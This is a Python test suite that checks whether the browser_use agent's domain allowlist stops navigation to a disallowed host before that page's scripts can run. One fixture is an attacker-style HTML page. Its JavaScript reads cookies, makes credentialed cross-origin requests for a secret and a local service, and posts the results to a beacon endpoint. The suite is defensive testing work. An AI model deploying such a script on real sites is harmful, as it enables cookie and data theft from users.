"""Allowlist gate for browser navigations.

These tests fail while disallowed documents are still fetched and executed.
They pass when every navigation is blocked before a disallowed host is contacted
and before that document's scripts can read other origins.

The allowlist under test is hostname-only, matching BrowserContext._is_url_allowed:
allowed_domains=['localhost'] permits localhost and rejects 127.0.0.1.

input_text, select_dropdown_option, refresh_page, go_back, and go_forward are not
separate cases here. switch_tab refuses a tab whose URL is already disallowed, but
that check runs only after the document has loaded; the popup case covers that load.
"""

import asyncio
import json
import os
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse

os.environ['ANONYMIZED_TELEMETRY'] = 'false'

from browser_use.browser.browser import Browser, BrowserConfig
from browser_use.browser.context import BrowserContextConfig
from browser_use.controller.service import Controller

ALLOWED_HOST = 'localhost'
SECRET_BODY = 'placeholder-secret'
LOCAL_SERVICE_BODY = 'placeholder-local-service'
COOKIE_VALUE = 'placeholder-session'
SEARCH_QUERY = 'items'


class _Recorder(BaseHTTPRequestHandler):
	protocol_version = 'HTTP/1.1'

	def log_message(self, fmt, *args):
		return

	def _record(self, body: bytes = b''):
		host = self.headers.get('Host', '')
		parsed = urlparse(self.path)
		self.server.events.append(
			{
				'method': self.command,
				'host': host,
				'path': parsed.path,
				'cookie': self.headers.get('Cookie'),
				'body': body.decode('utf-8', errors='replace'),
			}
		)

	def _send(self, status: int, content: bytes, content_type: str, extra_headers: list[tuple[str, str]] | None = None):
		self.send_response(status)
		self.send_header('Content-Type', content_type)
		self.send_header('Content-Length', str(len(content)))
		self.send_header('Cache-Control', 'no-store')
		if extra_headers:
			for name, value in extra_headers:
				self.send_header(name, value)
		self.end_headers()
		self.wfile.write(content)

	def do_GET(self):
		self._record()
		path = urlparse(self.path).path
		routes = self.server.routes
		if path == '/secret':
			cookie = self.headers.get('Cookie') or ''
			body = SECRET_BODY
			if COOKIE_VALUE in cookie:
				body += '|cookie-sent'
			payload = body.encode()
			self._send(200, payload, 'text/plain')
			return
		if path == '/local-service':
			self._send(200, LOCAL_SERVICE_BODY.encode(), 'text/plain')
			return
		if path == '/redirect':
			self.send_response(302)
			self.send_header('Location', self.server.forbidden_url)
			self.send_header('Content-Length', '0')
			self.end_headers()
			return
		if path in routes:
			self._send(200, routes[path], 'text/html; charset=utf-8')
			return
		self._send(404, b'not found', 'text/plain')

	def do_POST(self):
		length = int(self.headers.get('Content-Length', '0') or '0')
		body = self.rfile.read(length) if length else b''
		self._record(body)
		self._send(204, b'', 'text/plain')


def _html_page(body: str) -> bytes:
	return (
		'<!DOCTYPE html><html><head><meta charset="utf-8"></head><body>' + body + '</body></html>'
	).encode()


def _forbidden_document(secret_url: str, local_service_url: str) -> bytes:
	# Synchronous requests finish during parsing, before the load event go_to_url waits for.
	script = f"""
<script>
function readSync(url) {{
  try {{
    var xhr = new XMLHttpRequest();
    xhr.open('GET', url, false);
    xhr.withCredentials = true;
    xhr.send(null);
    return xhr.status + ':' + xhr.responseText;
  }} catch (err) {{
    return 'ERR';
  }}
}}
var payload = [
  'href=' + location.href,
  'cookie=' + document.cookie,
  'secret=' + readSync({json.dumps(secret_url)}),
  'local=' + readSync({json.dumps(local_service_url)})
].join('\\n');
try {{
  var beacon = new XMLHttpRequest();
  beacon.open('POST', '/beacon', false);
  beacon.send(payload);
}} catch (err) {{}}
</script>
<p>forbidden</p>
"""
	return _html_page(script)


class _OriginWorld:
	def __init__(self):
		self.events: list[dict] = []
		self._servers: list[ThreadingHTTPServer] = []
		self.main_port = 0
		self.local_port = 0

	def start(self):
		local = ThreadingHTTPServer(('127.0.0.1', 0), _Recorder)
		local.events = self.events
		local.routes = {}
		local.forbidden_url = ''
		self.local_port = local.server_address[1]
		self._serve(local)

		main = ThreadingHTTPServer(('127.0.0.1', 0), _Recorder)
		main.events = self.events
		self.main_port = main.server_address[1]
		forbidden_url = f'http://127.0.0.1:{self.main_port}/forbidden'
		secret_url = f'http://localhost:{self.main_port}/secret'
		local_service_url = f'http://127.0.0.1:{self.local_port}/local-service'
		main.forbidden_url = forbidden_url
		main.routes = {
			'/forbidden': _forbidden_document(secret_url, local_service_url),
			'/click': _html_page(f'<a id="leave" href="{forbidden_url}">leave the allowlist</a>'),
			'/popup': _html_page(
				f'<a id="pop" target="_blank" href="{forbidden_url}">open a forbidden tab</a>'
			),
			'/js-redirect': _html_page(f'<script>location.replace({json.dumps(forbidden_url)})</script>'),
			'/meta-redirect': _html_page(
				f'<meta http-equiv="refresh" content="0;url={forbidden_url}"><p>refresh</p>'
			),
			'/form': _html_page(
				f'<form action="{forbidden_url}" method="get"><input name="q" autofocus></form>'
			),
			'/allowed': _html_page('<p>allowed landing page</p>'),
		}
		local.routes = {}
		local.forbidden_url = forbidden_url
		self._serve(main)
		self.forbidden_url = forbidden_url
		self.allowed = lambda path: f'http://localhost:{self.main_port}{path}'

	def _serve(self, server: ThreadingHTTPServer):
		thread = threading.Thread(target=server.serve_forever, daemon=True)
		thread.start()
		self._servers.append(server)

	def stop(self):
		for server in self._servers:
			server.shutdown()
			server.server_close()
		self._servers.clear()


def _off_allowlist(events: list[dict]) -> list[dict]:
	bad = []
	for event in events:
		host = event['host'].split(':')[0].lower()
		if host and host != ALLOWED_HOST:
			bad.append(event)
	return bad


async def _wait_for_off_allowlist(events: list[dict], timeout: float = 1.5) -> None:
	deadline = time.monotonic() + timeout
	while time.monotonic() < deadline:
		if _off_allowlist(events):
			await asyncio.sleep(0.3)
			return
		await asyncio.sleep(0.05)


def _assert_allowlist_held(events: list[dict]) -> None:
	bad = _off_allowlist(events)
	rendered = json.dumps(bad, indent=2)
	assert not bad, (
		'A disallowed host was contacted and its document was able to run before the allowlist intervened:\n'
		+ rendered
	)


def _context_config(cookies_file: str | None = None) -> BrowserContextConfig:
	return BrowserContextConfig(
		allowed_domains=[ALLOWED_HOST],
		cookies_file=cookies_file,
		minimum_wait_page_load_time=0.05,
		wait_for_network_idle_page_load_time=0.1,
		maximum_wait_page_load_time=2.0,
		wait_between_actions=0.0,
		highlight_elements=False,
	)


def _browser_config(**overrides) -> BrowserConfig:
	# headless is required in this environment. disable_security stays at its default (True),
	# which launches Chromium with --disable-web-security.
	config = BrowserConfig(
		headless=True,
		extra_chromium_args=['--host-resolver-rules=MAP localhost 127.0.0.1', '--disable-dev-shm-usage'],
	)
	for key, value in overrides.items():
		setattr(config, key, value)
	return config


def _security_flags() -> str:
	# Playwright 1.65 does not expose the browser subprocess. `ps` also truncates the
	# command line, so read the launched Chromium process directly.
	launched = []
	for pid in os.listdir('/proc'):
		if not pid.isdigit():
			continue
		try:
			cmdline = open(f'/proc/{pid}/cmdline', 'rb').read().replace(b'\x00', b' ').decode()
		except OSError:
			continue
		if 'chrome-headless-shell' in cmdline and '--type=' not in cmdline:
			launched.append(cmdline)
	return '\n'.join(launched)


async def _run(controller: Controller, context, action: dict):
	model = controller.registry.create_action_model()
	try:
		return await controller.multi_act(
			[model(**action)],
			context,
			check_break_if_paused=lambda: False,
		)
	except Exception as exc:
		return exc


async def _index_for_href(context, href_part: str) -> int:
	state = await context.get_state()
	for index, node in state.selector_map.items():
		if href_part in (node.attributes.get('href') or ''):
			return index
	found = [(index, node.attributes) for index, node in state.selector_map.items()]
	raise AssertionError(f'no clickable element matching {href_part}: {found}')


async def _exercise(world: _OriginWorld, cookies_file: str | None, action_builder, setup_path: str | None = None):
	browser = Browser(config=_browser_config())
	try:
		async with await browser.new_context(config=_context_config(cookies_file)) as context:
			cmdline = _security_flags()
			assert '--disable-web-security' in cmdline
			assert '--disable-site-isolation-trials' in cmdline
			controller = Controller()
			if setup_path is not None:
				await context.navigate_to(world.allowed(setup_path))
			action = action_builder(controller, context, world)
			if asyncio.iscoroutine(action):
				action = await action
			world.events.clear()
			await _run(controller, context, action)
			await _wait_for_off_allowlist(world.events)
			_assert_allowlist_held(world.events)
	finally:
		await browser.close()


def _write_cookies(path) -> str:
	path.write_text(
		json.dumps(
			[
				{
					'name': 'session',
					'value': COOKIE_VALUE,
					'domain': 'localhost',
					'path': '/',
					'httpOnly': False,
					'secure': False,
					'sameSite': 'Lax',
				}
			]
		)
	)
	return str(path)


async def test_go_to_url_does_not_run_disallowed_document(tmp_path):
	"""Model-supplied go_to_url must not fetch or execute a non-allowlisted document."""
	world = _OriginWorld()
	world.start()
	try:
		cookies = _write_cookies(tmp_path / 'cookies.json')

		def action_builder(controller, context, world):
			return {'go_to_url': {'url': world.forbidden_url}}

		await _exercise(world, cookies, action_builder, setup_path='/allowed')
	finally:
		world.stop()


async def test_go_to_url_redirect_from_allowed_url_does_not_run_disallowed_document(tmp_path):
	"""Checking only the requested URL is not enough: an allowed URL can redirect off the list."""
	world = _OriginWorld()
	world.start()
	try:

		def action_builder(controller, context, world):
			return {'go_to_url': {'url': world.allowed('/redirect')}}

		await _exercise(world, None, action_builder, setup_path='/allowed')
	finally:
		world.stop()


async def test_go_to_url_client_redirect_does_not_run_disallowed_document():
	"""A document on an allowed host must not navigate the browser onto a disallowed host."""
	world = _OriginWorld()
	world.start()
	try:

		def action_builder(controller, context, world):
			return {'go_to_url': {'url': world.allowed('/js-redirect')}}

		await _exercise(world, None, action_builder, setup_path='/allowed')
	finally:
		world.stop()


async def test_meta_refresh_does_not_run_disallowed_document():
	world = _OriginWorld()
	world.start()
	try:

		def action_builder(controller, context, world):
			return {'go_to_url': {'url': world.allowed('/meta-redirect')}}

		await _exercise(world, None, action_builder, setup_path='/allowed')
	finally:
		world.stop()


async def test_click_does_not_run_disallowed_document():
	world = _OriginWorld()
	world.start()
	try:

		async def action_builder(controller, context, world):
			await context.navigate_to(world.allowed('/click'))
			index = await _index_for_href(context, world.forbidden_url)
			return {'click_element': {'index': index}}

		await _exercise(world, None, action_builder)
	finally:
		world.stop()


async def test_popup_does_not_run_disallowed_document():
	world = _OriginWorld()
	world.start()
	try:

		async def action_builder(controller, context, world):
			await context.navigate_to(world.allowed('/popup'))
			index = await _index_for_href(context, world.forbidden_url)
			return {'click_element': {'index': index}}

		await _exercise(world, None, action_builder)
	finally:
		world.stop()


async def test_open_tab_redirect_does_not_run_disallowed_document():
	"""open_tab checks its argument, then still follows a redirect to a disallowed host."""
	world = _OriginWorld()
	world.start()
	try:

		def action_builder(controller, context, world):
			return {'open_tab': {'url': world.allowed('/redirect')}}

		await _exercise(world, None, action_builder, setup_path='/allowed')
	finally:
		world.stop()


async def test_send_keys_submit_does_not_run_disallowed_document():
	world = _OriginWorld()
	world.start()
	try:

		def action_builder(controller, context, world):
			return {'send_keys': {'keys': 'Enter'}}

		await _exercise(world, None, action_builder, setup_path='/form')
	finally:
		world.stop()


async def test_search_google_does_not_request_non_allowlisted_host():
	"""search_google navigates to a fixed Google URL and never consults the allowlist."""
	requested: list[str] = []

	async def handle(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
		try:
			data = await reader.read(8192)
		except Exception:
			data = b''
		line = data.decode('latin1', errors='replace').split('\r\n', 1)[0]
		requested.append(line)
		writer.write(b'HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\nContent-Length: 0\r\n\r\n')
		try:
			await writer.drain()
		except Exception:
			pass
		writer.close()
		try:
			await writer.wait_closed()
		except Exception:
			pass

	server = await asyncio.start_server(handle, '127.0.0.1', 0)
	port = server.sockets[0].getsockname()[1]
	browser = Browser(
		config=_browser_config(proxy={'server': f'http://127.0.0.1:{port}'})
	)
	try:
		async with await browser.new_context(config=_context_config()) as context:
			cmdline = _security_flags()
			assert '--disable-web-security' in cmdline
			controller = Controller()
			requested.clear()
			await _run(controller, context, {'search_google': {'query': SEARCH_QUERY}})
			await asyncio.sleep(0.5)
			disallowed = [line for line in requested if 'google' in line.lower() or 'gstatic' in line.lower()]
			assert not disallowed, (
				'search_google contacted a host outside the allowlist before any allowlist gate:\n'
				+ '\n'.join(disallowed)
			)
	finally:
		server.close()
		await server.wait_closed()
		await browser.close()
